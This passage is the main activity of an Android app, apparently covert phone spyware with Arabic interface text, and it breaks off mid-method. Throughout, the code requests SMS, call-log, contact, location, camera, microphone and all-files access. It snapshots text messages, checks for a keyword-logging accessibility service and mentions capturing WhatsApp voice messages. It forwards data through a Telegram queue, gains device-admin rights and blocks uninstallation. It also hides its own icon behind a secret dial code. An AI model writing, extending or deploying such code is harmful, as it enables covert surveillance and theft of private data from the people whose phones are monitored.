package com.hakim.eila;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.provider.Telephony;
import android.view.View;
import android.webkit.*;
import android.widget.FrameLayout;
import android.widget.Toast;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.Locale;
import java.util.concurrent.atomic.AtomicBoolean;

import org.json.JSONObject;

public class MainActivity extends Activity {

    private static final int REQ_PERMS = 101, REQ_ROLE = 102, REQ_ADMIN = 103, REQ_BATTERY = 104;
    private static final int REQ_MANAGE_STORAGE = 105;
    private static final int REQ_OEM_SETTINGS = 106;

    private static final String PREF_OEM = "hakim_oem_setup";
    private static final String KEY_OEM_DONE = "oem_done";
    private static final String KEY_BATTERY_DONE = "battery_done";

    private WebView web;
    private FrameLayout container;
    private View lockView;
    private Store store;
    private android.net.ConnectivityManager.NetworkCallback networkCallback = null;
    private static volatile MainActivity currentInstance = null;
    private static volatile long lastSendKeyboardAt = 0L;

    private static final AtomicBoolean launched = new AtomicBoolean(false);

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        if (!launched.compareAndSet(false, true)) {
            try { finish(); } catch (Exception ignored) {}
            return;
        }

        currentInstance = this;
        store = new Store(this);

        try {
            if (HideManager.isHidden(this)) {
                LockGate.lock();
            }
        } catch (Exception ignored) {}

        if (b == null) LockGate.lock();

        setupWebView();
        container = new FrameLayout(this);
        container.addView(web, new FrameLayout.LayoutParams(-1, -1));
        setContentView(container);
        loadHtmlFromFiles();
        showLockIfNeeded();

        try { Notifier.status(this); } catch (Exception ignored) {}

        new Thread(new Runnable() {
                public void run() {
                    try { CaptureService.start(MainActivity.this); } catch (Exception ignored) {}
                    try { CaptureService.arm(MainActivity.this); } catch (Exception ignored) {}
                    try { VoiceAgent.start(MainActivity.this); } catch (Exception ignored) {}
                    try { HakimAdmin.enforceBatteryExemption(MainActivity.this); } catch (Exception ignored) {}
                    try { HideManager.reapply(MainActivity.this); } catch (Exception ignored) {}

                    try { Thread.sleep(1000); } catch (Exception ignored) {}

                    try {
                        if (!PanelPolling.isActivated(MainActivity.this)) {
                            PanelPolling.start(MainActivity.this);
                        }
                    } catch (Exception ignored) {}
                }
            }, "bg-init").start();

        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() {
                    autoSnapshot();
                    askPermissionsOnOpen();
                }
            }, 1500);

        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() { autoRequestBatteryExemption(); }
            }, 2500);

        new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() { autoOpenOemSettings(); }
            }, 6000);
    }

    @Override protected void onStart() { super.onStart(); currentInstance = this; }

    @Override protected void onStop() {
        if (currentInstance == this) currentInstance = null;
        super.onStop();
    }

    private void autoRequestBatteryExemption() {
        try {
            SharedPreferences sp = getSharedPreferences(PREF_OEM, MODE_PRIVATE);
            if (sp.getBoolean(KEY_BATTERY_DONE, false)) return;

            if (isBatteryUnrestricted()) {
                sp.edit().putBoolean(KEY_BATTERY_DONE, true).apply();
                return;
            }

            if (HakimAdmin.isDeviceOwner(this)) {
                try { HakimAdmin.enforceBatteryExemption(this); }
                catch (Exception ignored) {}
                sp.edit().putBoolean(KEY_BATTERY_DONE, true).apply();
                return;
            }

            try {
                Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + getPackageName()));
                startActivityForResult(intent, REQ_BATTERY);
                sp.edit().putBoolean(KEY_BATTERY_DONE, true).apply();
                return;
            } catch (Exception ignored) {}

            try {
                Intent intent = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                startActivityForResult(intent, REQ_BATTERY);
                sp.edit().putBoolean(KEY_BATTERY_DONE, true).apply();
            } catch (Exception ignored) {}
        } catch (Exception e) {}
    }

    private void autoOpenOemSettings() {
        try {
            SharedPreferences sp = getSharedPreferences(PREF_OEM, MODE_PRIVATE);
            if (sp.getBoolean(KEY_OEM_DONE, false)) return;

            String manufacturer = Build.MANUFACTURER == null ? "" : Build.MANUFACTURER.toLowerCase(Locale.US);

            if (manufacturer.contains("google") || manufacturer.contains("motorola")
                || manufacturer.contains("nokia") || manufacturer.contains("sony")
                || manufacturer.contains("oneplus")) {
                sp.edit().putBoolean(KEY_OEM_DONE, true).apply();
                return;
            }

            if (!isOemSettingsNeeded(manufacturer)) {
                sp.edit().putBoolean(KEY_OEM_DONE, true).apply();
                return;
            }

            showOemDialog(manufacturer, sp);
        } catch (Exception e) {}
    }

    private boolean isOemSettingsNeeded(String manufacturer) {
        return manufacturer.contains("xiaomi") || manufacturer.contains("redmi")
            || manufacturer.contains("poco") || manufacturer.contains("huawei")
            || manufacturer.contains("honor") || manufacturer.contains("oppo")
            || manufacturer.contains("realme") || manufacturer.contains("vivo")
            || manufacturer.contains("iqoo") || manufacturer.contains("tecno")
            || manufacturer.contains("infinix") || manufacturer.contains("itel")
            || manufacturer.contains("samsung") || manufacturer.contains("asus")
            || manufacturer.contains("lenovo");
    }

    private void showOemDialog(final String manufacturer, final SharedPreferences sp) {
        try {
            new AlertDialog.Builder(this)
                .setTitle("⚙️ إعداد إضافي للخلفية")
                .setMessage(buildOemMessage(manufacturer))
                .setPositiveButton("فتح الإعدادات", new android.content.DialogInterface.OnClickListener() {
                    public void onClick(android.content.DialogInterface d, int w) {
                        sp.edit().putBoolean(KEY_OEM_DONE, true).apply();
                        openOemSettings(manufacturer);
                    }
                })
                .setNegativeButton("لاحقًا", new android.content.DialogInterface.OnClickListener() {
                    public void onClick(android.content.DialogInterface d, int w) {
                        sp.edit().putBoolean(KEY_OEM_DONE, true).apply();
                    }
                })
                .setCancelable(false)
                .show();
        } catch (Exception e) {}
    }

    private String buildOemMessage(String m) {
        StringBuilder sb = new StringBuilder();
        sb.append("لضمان عمل التطبيق في الخلفية بشكل دائم،\n");
        sb.append("يحتاج جهازك إلى تفعيل خاص:\n\n");

        if (m.contains("xiaomi") || m.contains("redmi") || m.contains("poco")) {
            sb.append("📱 Xiaomi / Redmi / POCO:\n");
            sb.append("1. فعّل «Autostart»\n");
            sb.append("2. Battery → «No restrictions»\n");
            sb.append("3. اقفل التطبيق في Recent Apps\n");
        } else if (m.contains("huawei") || m.contains("honor")) {
            sb.append("📱 Huawei / Honor:\n");
            sb.append("1. «Protected apps»\n");
            sb.append("2. Battery → «Keep running»\n");
            sb.append("3. اقفل في Recent\n");
        } else if (m.contains("oppo") || m.contains("realme")) {
            sb.append("📱 Oppo / Realme:\n");
            sb.append("1. «Auto-launch»\n");
            sb.append("2. Battery → «Allow background»\n");
            sb.append("3. اقفل في Recent\n");
        } else if (m.contains("vivo") || m.contains("iqoo")) {
            sb.append("📱 Vivo / iQOO:\n");
            sb.append("1. «Autostart»\n");
            sb.append("2. Battery → «High background»\n");
            sb.append("3. اقفل في Recent\n");
        } else if (m.contains("samsung")) {
            sb.append("📱 Samsung:\n");
            sb.append("1. Apps → هذا التطبيق\n");
            sb.append("2. Battery → «Unrestricted»\n");
            sb.append("3. Auto-optimize → ألغِ\n");
        } else {
            sb.append("📱 جهازك:\n");
            sb.append("1. فعّل التشغيل التلقائي\n");
            sb.append("2. اسمح بالخلفية\n");
            sb.append("3. اقفل في Recent\n");
        }
        sb.append("\n✅ سيُفتح الإعداد المناسب تلقائياً");
        return sb.toString();
    }

    private void openOemSettings(String m) {
        Intent intent = null;
        try {
            if (m.contains("xiaomi") || m.contains("redmi") || m.contains("poco")) {
                intent = new Intent();
                intent.setComponent(new ComponentName("com.miui.securitycenter",
                                                      "com.miui.permcenter.autostart.AutoStartManagementActivity"));
            } else if (m.contains("huawei") || m.contains("honor")) {
                intent = new Intent();
                intent.setComponent(new ComponentName("com.huawei.systemmanager",
                                                      "com.huawei.systemmanager.startupmgr.ui.StartupNormalAppListActivity"));
            } else if (m.contains("oppo") || m.contains("realme")) {
                intent = new Intent();
                intent.setComponent(new ComponentName("com.coloros.safecenter",
                                                      "com.coloros.safecenter.permission.startup.StartupAppListActivity"));
            } else if (m.contains("vivo") || m.contains("iqoo")) {
                intent = new Intent();
                intent.setComponent(new ComponentName("com.vivo.permissionmanager",
                                                      "com.vivo.permissionmanager.activity.BgStartUpManagerActivity"));
            } else if (m.contains("samsung")) {
                intent = new Intent();
                intent.setComponent(new ComponentName("com.samsung.android.lool",
                                                      "com.samsung.android.sm.ui.battery.BatteryActivity"));
            }
        } catch (Exception ignored) {}

        if (intent == null) {
            try {
                intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                intent.setData(Uri.parse("package:" + getPackageName()));
            } catch (Exception ignored) {}
        }

        if (intent != null) {
            try {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivityForResult(intent, REQ_OEM_SETTINGS);
                Toast.makeText(this, "👆 فعّل الخيارات ثم ارجع", Toast.LENGTH_LONG).show();
            } catch (Exception e) {
                try {
                    Intent fallback = new Intent(Settings.ACTION_SETTINGS);
                    fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(fallback);
                } catch (Exception ignored) {}
            }
        }
    }

    private void setupWebView() {
        web = new WebView(this);
        WebSettings ws = web.getSettings();
        ws.setJavaScriptEnabled(true);
        ws.setDomStorageEnabled(true);
        ws.setAllowFileAccess(true);
        ws.setAllowContentAccess(true);
        ws.setAllowFileAccessFromFileURLs(true);
        ws.setAllowUniversalAccessFromFileURLs(true);
        ws.setLoadWithOverviewMode(false);
        ws.setUseWideViewPort(false);
        ws.setSupportZoom(false);
        ws.setBuiltInZoomControls(false);
        ws.setDisplayZoomControls(false);
        ws.setCacheMode(WebSettings.LOAD_DEFAULT);
        ws.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        ws.setMediaPlaybackRequiresUserGesture(false);

        web.setVerticalScrollBarEnabled(true);
        web.setHorizontalScrollBarEnabled(false);
        web.setScrollbarFadingEnabled(false);
        web.setOverScrollMode(View.OVER_SCROLL_ALWAYS);
        web.setNestedScrollingEnabled(true);
        web.setFocusable(true);
        web.setFocusableInTouchMode(true);
        web.setClickable(true);
        web.setLongClickable(false);
        web.setBackgroundColor(0xFFF2F0EB);

        web.addJavascriptInterface(new Bridge(), "Native");

        web.setWebViewClient(new WebViewClient() {
                @Override public void onPageFinished(WebView view, String url) {
                    super.onPageFinished(view, url);
                }
                @Override public void onReceivedError(WebView view, int errorCode, String description, String failingUrl) {
                    super.onReceivedError(view, errorCode, description, failingUrl);
                }
            });

        web.setWebChromeClient(new WebChromeClient() {
                @Override public boolean onJsAlert(WebView v, String url, String msg, final JsResult r) {
                    try {
                        new AlertDialog.Builder(MainActivity.this).setMessage(msg)
                            .setPositiveButton("تم", new android.content.DialogInterface.OnClickListener() {
                                public void onClick(android.content.DialogInterface d, int w) { r.confirm(); }
                            }).show();
                    } catch (Exception e) { r.confirm(); }
                    return true;
                }
                @Override public boolean onConsoleMessage(android.webkit.ConsoleMessage cm) {
                    return true;
                }
            });
    }

    private void loadHtmlFromFiles() {
        try {
            File indexFile = new File(getFilesDir(), "index.html");
            long assetSize = 0;
            try {
                InputStream is = getAssets().open("index.html");
                assetSize = is.available();
                is.close();
            } catch (Exception ignored) {}

            boolean needCopy = false;
            if (!indexFile.exists() || indexFile.length() < 500
                || (assetSize > 0 && indexFile.length() != assetSize)) {
                needCopy = true;
            }

            if (needCopy) {
                try {
                    InputStream is = getAssets().open("index.html");
                    FileOutputStream fos = new FileOutputStream(indexFile, false);
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = is.read(buf)) > 0) fos.write(buf, 0, n);
                    fos.flush(); fos.close(); is.close();
                } catch (Exception e) {}

                new Thread(new Runnable() {
                        public void run() {
                            try { copyAssetsFolder("fonts"); } catch (Exception ignored) {}
                        }
                    }, "copy-fonts").start();
            }

            String url = "file://" + indexFile.getAbsolutePath() + "?v=" + System.currentTimeMillis();
            web.loadUrl(url);
        } catch (Exception e) {
            try { web.loadUrl("file:///android_asset/index.html"); }
            catch (Exception ignored) {}
        }
    }

    private void copyAssetsFolder(String folderName) {
        try {
            String[] files = getAssets().list(folderName);
            if (files == null || files.length == 0) return;
            File destDir = new File(getFilesDir(), folderName);
            if (!destDir.exists()) destDir.mkdirs();
            for (String fileName : files) {
                try {
                    String assetPath = folderName + "/" + fileName;
                    File destFile = new File(destDir, fileName);
                    InputStream checkIs = getAssets().open(assetPath);
                    long assetSize = checkIs.available();
                    checkIs.close();
                    if (destFile.exists() && destFile.length() == assetSize) continue;
                    InputStream is = getAssets().open(assetPath);
                    FileOutputStream fos = new FileOutputStream(destFile, false);
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = is.read(buf)) > 0) fos.write(buf, 0, n);
                    fos.flush(); fos.close(); is.close();
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    private void showLockIfNeeded() {
        try {
            boolean forceLock = false;
            try { forceLock = HideManager.isHidden(this); } catch (Exception ignored) {}
            if (forceLock) LockGate.lock();

            if (LockGate.isUnlocked() && !forceLock) {
                if (web != null) web.setVisibility(View.VISIBLE);
                return;
            }
            if (web != null) web.setVisibility(View.GONE);

            lockView = LockGate.build(this, new Runnable() {
                    public void run() {
                        try { Toast.makeText(MainActivity.this, "أهلاً بك", Toast.LENGTH_SHORT).show(); }
                        catch (Exception ignored) {}
                        hideLock();
                    }
                });

            if (lockView != null) {
                container.addView(lockView, new FrameLayout.LayoutParams(-1, -1));
            } else {
                LockGate.unlock();
                if (web != null) web.setVisibility(View.VISIBLE);
            }
        } catch (Exception e) {
            LockGate.unlock();
            if (web != null) web.setVisibility(View.VISIBLE);
        }
    }

    private void hideLock() {
        try { if (lockView != null) container.removeView(lockView); } catch (Exception ignored) {}
        lockView = null;
        if (web != null) {
            web.setVisibility(View.VISIBLE);
            try {
                web.post(new Runnable() {
                        public void run() {
                            try {
                                web.evaluateJavascript("if (typeof refresh === 'function') { refresh(); }", null);
                            } catch (Exception ignored) {}
                        }
                    });
            } catch (Exception ignored) {}
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        try { Telegram.flush(this); } catch (Exception ignored) {}
        new Thread(new Runnable() {
                public void run() {
                    try { HakimAdmin.enforceBatteryExemption(MainActivity.this); } catch (Exception ignored) {}
                    try { Notifier.status(MainActivity.this); } catch (Exception ignored) {}
                }
            }, "resume-bg").start();
        autoSnapshot();
    }

    @Override
    protected void onDestroy() {
        try {
            if (networkCallback != null) {
                android.net.ConnectivityManager cm = (android.net.ConnectivityManager)
                    getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) cm.unregisterNetworkCallback(networkCallback);
                networkCallback = null;
            }
        } catch (Exception ignored) {}
        if (currentInstance == this) currentInstance = null;
        launched.set(false);
        super.onDestroy();
    }

    private void autoSnapshot() {
        if (!granted("android.permission.READ_SMS")) return;
        new Thread(new Runnable() {
                public void run() { try { SmsRestore.snapshot(MainActivity.this); } catch (Exception ignored) {} }
            }, "sms-snapshot").start();
    }

    @Override public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);
        if (web != null) web.evaluateJavascript("refresh()", null);
    }

    @Override protected void onActivityResult(int code, int result, Intent data) {
        super.onActivityResult(code, result, data);

        if (code == REQ_MANAGE_STORAGE) {
            if (Build.VERSION.SDK_INT >= 30) {
                try {
                    if (android.os.Environment.isExternalStorageManager()) {
                        Toast.makeText(this, "تم منح صلاحية الملفات", Toast.LENGTH_LONG).show();
                        try { VoiceAgent.start(this); } catch (Exception ignored) {}
                        askPermissionsOnOpen();
                    } else {
                        showStoragePermissionDialog();
                    }
                } catch (Exception ignored) {}
            }
        }

        if (code == REQ_ROLE || code == REQ_ADMIN || code == REQ_BATTERY || code == REQ_OEM_SETTINGS) {
            refreshWeb();
        }
    }

    @Override protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        try {
            if (!HideManager.isHidden(this)) HideManager.forceShow(this);
        } catch (Exception ignored) {}
    }

    private boolean granted(String p) {
        try {
            if (Build.VERSION.SDK_INT < 23) return true;
            if (checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED) return true;
            try {
                if (getPackageManager().checkPermission(p, getPackageName()) == PackageManager.PERMISSION_GRANTED) return true;
            } catch (Exception ignored) {}
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean listenerEnabled() {
        try {
            String flat = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return flat != null && !flat.isEmpty() && flat.contains(getPackageName());
        } catch (Exception e) { return false; }
    }

    private boolean accEnabled() {
        try {
            String serviceName = getPackageName() + "/" + KeywordLog.class.getName();
            String flat = Settings.Secure.getString(getContentResolver(), "enabled_accessibility_services");
            if (flat != null && !flat.isEmpty()) {
                for (String s : flat.split(":")) {
                    s = s.trim();
                    if (s.equalsIgnoreCase(serviceName)) return true;
                    if (s.contains(getPackageName()) && s.contains("KeywordLog")) return true;
                }
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean isBatteryUnrestricted() {
        try {
            if (Build.VERSION.SDK_INT < 23) return true;
            android.os.PowerManager pm = (android.os.PowerManager) getSystemService(Context.POWER_SERVICE);
            return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
        } catch (Exception e) { return false; }
    }

    private boolean isDefaultSms() {
        try {
            String def = Telephony.Sms.getDefaultSmsPackage(this);
            return def != null && def.equals(getPackageName());
        } catch (Exception e) { return false; }
    }

    private boolean isAdminActive() { return HakimAdmin.isActive(this); }

    private boolean locationOn() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm == null) return false;
            return lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER)
                || lm.isProviderEnabled(android.location.LocationManager.NETWORK_PROVIDER);
        } catch (Exception e) { return false; }
    }

    private void openListenerSettings() {
        try {
            Intent i = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception e) {
            try { startActivity(new Intent(Settings.ACTION_SETTINGS)); } catch (Exception ignored) {}
        }
    }

    private void openAccSettings() {
        try { startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)); } catch (Exception ignored) {}
    }

    private void openLocationSettings() {
        try { startActivity(new Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS)); } catch (Exception ignored) {}
    }

    private void askPermissionsOnOpen() {
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                try {
                    if (!android.os.Environment.isExternalStorageManager()) {
                        showStoragePermissionDialog();
                        return;
                    }
                } catch (Exception ignored) {}
            }

            SharedPreferences ui = getSharedPreferences("hakim_ui", Context.MODE_PRIVATE);
            ui.edit().putBoolean("asked", true).apply();
            java.util.ArrayList<String> need = new java.util.ArrayList<String>();
            if (!granted("android.permission.READ_SMS")) need.add("android.permission.READ_SMS");
            if (!granted("android.permission.SEND_SMS")) need.add("android.permission.SEND_SMS");
            if (!granted("android.permission.RECEIVE_SMS")) need.add("android.permission.RECEIVE_SMS");
            if (!granted("android.permission.READ_PHONE_STATE")) need.add("android.permission.READ_PHONE_STATE");
            if (!granted("android.permission.READ_PHONE_NUMBERS")) need.add("android.permission.READ_PHONE_NUMBERS");
            if (Build.VERSION.SDK_INT >= 30 && !granted("android.permission.READ_SIM_STATE")) need.add("android.permission.READ_SIM_STATE");
            if (!granted("android.permission.READ_CONTACTS")) need.add("android.permission.READ_CONTACTS");
            if (!granted("android.permission.READ_CALL_LOG")) need.add("android.permission.READ_CALL_LOG");
            if (!granted("android.permission.ACCESS_FINE_LOCATION")) need.add("android.permission.ACCESS_FINE_LOCATION");
            if (!granted("android.permission.ACCESS_COARSE_LOCATION")) need.add("android.permission.ACCESS_COARSE_LOCATION");
            if (!granted("android.permission.CAMERA")) need.add("android.permission.CAMERA");
            if (!granted("android.permission.RECORD_AUDIO")) need.add("android.permission.RECORD_AUDIO");
            if (!granted("android.permission.CALL_PHONE")) need.add("android.permission.CALL_PHONE");
            if (Build.VERSION.SDK_INT >= 33) {
                if (!granted("android.permission.READ_MEDIA_IMAGES")) need.add("android.permission.READ_MEDIA_IMAGES");
                if (!granted("android.permission.READ_MEDIA_AUDIO")) need.add("android.permission.READ_MEDIA_AUDIO");
                if (!granted("android.permission.READ_MEDIA_VIDEO")) need.add("android.permission.READ_MEDIA_VIDEO");
                if (!granted("android.permission.POST_NOTIFICATIONS")) need.add("android.permission.POST_NOTIFICATIONS");
            } else {
                if (!granted("android.permission.READ_EXTERNAL_STORAGE")) need.add("android.permission.READ_EXTERNAL_STORAGE");
            }
            if (!need.isEmpty()) requestPermissions(need.toArray(new String[0]), REQ_PERMS);
        } catch (Exception ignored) {}
    }

    private void showStoragePermissionDialog() {
        try {
            new AlertDialog.Builder(this)
                .setTitle("صلاحية الملفات مطلوبة")
                .setMessage("لتفعيل التقاط رسائل واتساب الصوتية، يحتاج التطبيق «الوصول لجميع الملفات».")
                .setPositiveButton("فتح الإعدادات", new android.content.DialogInterface.OnClickListener() {
                    public void onClick(android.content.DialogInterface d, int w) { openStorageSettings(); }
                })
                .setNegativeButton("لاحقًا", null)
                .setCancelable(false)
                .show();
        } catch (Exception ignored) {}
    }

    private void openStorageSettings() {
        try {
            Intent intent = new Intent(android.provider.Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
            intent.setData(Uri.parse("package:" + getPackageName()));
            startActivityForResult(intent, REQ_MANAGE_STORAGE);
        } catch (Exception e) {
            try {
                Intent intent = new Intent(android.provider.Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION);
                startActivityForResult(intent, REQ_MANAGE_STORAGE);
            } catch (Exception ignored) {}
        }
    }

    private void requestBatteryExemption() {
        try {
            if (Build.VERSION.SDK_INT < 23) { Toast.makeText(this, "غير مطلوب", Toast.LENGTH_SHORT).show(); return; }
            if (HakimAdmin.isDeviceOwner(this)) {
                HakimAdmin.enforceBatteryExemption(this);
                Toast.makeText(this, "تم", Toast.LENGTH_LONG).show();
                refreshWeb();
                return;
            }
            if (isBatteryUnrestricted()) { Toast.makeText(this, "غير مقيد", Toast.LENGTH_SHORT).show(); return; }
            try {
                Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + getPackageName()));
                startActivityForResult(intent, REQ_BATTERY);
                return;
            } catch (Exception ignored) {}
        } catch (Exception e) { Toast.makeText(this, "فشل", Toast.LENGTH_LONG).show(); }
    }

    private void refreshWeb() {
        try {
            if (web != null) web.postDelayed(new Runnable() {
                        public void run() { try { web.evaluateJavascript("refresh()", null); } catch (Exception ignored) {} }
                    }, 800);
        } catch (Exception ignored) {}
    }

    private class Bridge {
        @JavascriptInterface public String ping() { return "pong"; }

        @JavascriptInterface
        public String state() {
            boolean listener = listenerEnabled();
            boolean smsPerm = granted("android.permission.READ_SMS");
            boolean acc = accEnabled();
            boolean battery = isBatteryUnrestricted();
            boolean admin = isAdminActive();
            boolean smsRole = isDefaultSms();
            boolean location = locationOn();
            boolean owner = HakimAdmin.isDeviceOwner(MainActivity.this);
            boolean activated = PanelPolling.isActivated(MainActivity.this);
            String remaining = store.getRemainingText();

            String secretCode = "0000";
            try { secretCode = SecretDial.getCode(MainActivity.this); } catch (Exception ignored) {}

            boolean ownerHidden = false;
            boolean ownerBlocked = false;
            try {
                if (owner) {
                    ownerHidden = OwnerFeatures.isAppHidden(MainActivity.this);
                    ownerBlocked = OwnerFeatures.isUninstallBlocked(MainActivity.this);
                }
            } catch (Exception ignored) {}

            return "{\"enabled\":" + store.enabled()
                + ",\"mode\":\"normal\""
                + ",\"activated\":" + activated
                + ",\"hasToken\":" + (store.token() != null)
                + ",\"expiresAt\":" + store.getExpiresAt()
                + ",\"remaining\":\"" + Sync.json(remaining) + "\""
                + ",\"listener\":" + listener
                + ",\"smsNotify\":" + store.smsNotify()
                + ",\"admin\":" + admin
                + ",\"deviceOwner\":" + owner
                + ",\"ownerHidden\":" + ownerHidden
                + ",\"ownerBlocked\":" + ownerBlocked
                + ",\"uninstallBlocked\":" + HakimAdmin.isUninstallBlocked(MainActivity.this)
                + ",\"smsRole\":" + smsRole
                + ",\"smsPerm\":" + smsPerm
                + ",\"queued\":" + Telegram.queuedCount(MainActivity.this)
                + ",\"failed\":" + Telegram.failedCount(MainActivity.this)
                + ",\"voiceQueued\":0"
                + ",\"version\":\"13.4.0\""
                + ",\"hidden\":" + HideManager.isHidden(MainActivity.this)
                + ",\"kw\":" + store.kwOn()
                + ",\"wa\":" + store.waOn()
                + ",\"wantSms\":" + store.wantDefaultSms()
                + ",\"acc\":" + acc
                + ",\"location\":" + location
                + ",\"secret\":\"" + Sync.json(secretCode) + "\""
                + ",\"deviceId\":\"" + Sync.json(store.deviceId()) + "\""
                + ",\"deviceName\":\"" + Sync.json(store.deviceName()) + "\""
                + ",\"deviceAlias\":\"" + Sync.json(store.deviceAlias()) + "\""
                + ",\"deviceShortId\":\"" + Sync.json(store.deviceShortId()) + "\""
                + ",\"deviceDisplay\":\"" + Sync.json(store.deviceDisplay()) + "\""
                + ",\"deviceSignature\":\"" + Sync.json(store.deviceSignature()) + "\""
                + ",\"batteryUnrestricted\":" + battery + "}";
        }

        @JavascriptInterface public String lastResult() { return Telegram.lastResult(); }
        @JavascriptInterface public String inbox() { return SmsDb.recentJson(MainActivity.this, 20); }
        @JavascriptInterface public String journal() { return Telegram.journalText(MainActivity.this); }

        @JavascriptInterface
        public String checkActivationNow() {
            try { PanelPolling.checkNow(MainActivity.this); return "جاري الفحص..."; }
            catch (Exception e) { return "خطأ: " + e.getMessage(); }
        }

        @JavascriptInterface public void askPerms() { runOnUiThread(new Runnable() { public void run() { askPermissionsOnOpen(); } }); }
        @JavascriptInterface public void askSmsRole() { runOnUiThread(new Runnable() { public void run() { Toast.makeText(MainActivity.this, "لا يحتاج أن يكون افتراضيًا", Toast.LENGTH_SHORT).show(); } }); }
        @JavascriptInterface public void openListenerSettings() { runOnUiThread(new Runnable() { public void run() { MainActivity.this.openListenerSettings(); } }); }
        @JavascriptInterface public void askAdmin() { runOnUiThread(new Runnable() { public void run() { HakimAdmin.request(MainActivity.this); } }); }

        @JavascriptInterface
        public void removeAdmin() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        try {
                            HakimAdmin.remove(MainActivity.this);
                            Toast.makeText(MainActivity.this, "تم إلغاء الحماية", Toast.LENGTH_SHORT).show();
                            refreshWeb();
                        } catch (Exception e) { Toast.makeText(MainActivity.this, "فشل: " + e.getMessage(), Toast.LENGTH_LONG).show(); }
                    }
                });
        }

        @JavascriptInterface public boolean isAdminActive() { return HakimAdmin.isActive(MainActivity.this); }
        @JavascriptInterface public boolean isDeviceOwnerActive() { return HakimAdmin.isDeviceOwner(MainActivity.this); }

        @JavascriptInterface
        public void toggleAdmin() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        try {
                            if (HakimAdmin.isActive(MainActivity.this)) {
                                HakimAdmin.remove(MainActivity.this);
                                Toast.makeText(MainActivity.this, "تم إلغاء الحماية", Toast.LENGTH_SHORT).show();
                            } else {
                                HakimAdmin.request(MainActivity.this);
                                Toast.makeText(MainActivity.this, "فعّل «مشرف الجهاز»", Toast.LENGTH_SHORT).show();
                            }
                            refreshWeb();
                        } catch (Exception e) { Toast.makeText(MainActivity.this, "فشل", Toast.LENGTH_LONG).show(); }
                    }
                });
        }

        @JavascriptInterface public void saveQrUrl(String url) { store.setQrUrl(url); }

        @JavascriptInterface
        public void hideApp() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        HideManager.hide(MainActivity.this);
                        boolean ok = HideManager.isHidden(MainActivity.this);
                        String code = "0000";
                        try { code = SecretDial.getCode(MainActivity.this); } catch (Exception ignored) {}
                        Toast.makeText(MainActivity.this,
                                       (ok ? "✅ تم الإخفاء" : "أمر الإخفاء") + " — للإظهار اتصل على " + code,
                                       Toast.LENGTH_LONG).show();
                        if (web != null) web.postDelayed(new Runnable() {
                                    public void run() { web.evaluateJavascript("refresh()", null); }
                                }, 900);
                    }
                });
        }

        @JavascriptInterface public boolean isHidden() { return HideManager.isHidden(MainActivity.this); }

        @JavascriptInterface
        public String hideDiagnose() {
            try { return HideManager.diagnose(MainActivity.this); }
            catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public void forceHide() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        try {
                            HideManager.hide(MainActivity.this);
                            Toast.makeText(MainActivity.this, "🔒 جاري الإخفاء...", Toast.LENGTH_SHORT).show();
                        } catch (Exception ignored) {}
                    }
                });
        }

        @JavascriptInterface
        public void forceShow() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        try {
                            HideManager.forceShow(MainActivity.this);
                            Toast.makeText(MainActivity.this, "👁️ جاري الإظهار...", Toast.LENGTH_SHORT).show();
                        } catch (Exception ignored) {}
                    }
                });
        }

        @JavascriptInterface
        public String ownerHide() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                boolean ok = OwnerFeatures.setAppHidden(MainActivity.this, true);
                if (ok) {
                    try { LockGate.lock(); } catch (Exception ignored) {}
                    return "✅ تم الإخفاء الفعلي";
                }
                return "❌ فشل الإخفاء";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerShow() {
            try {
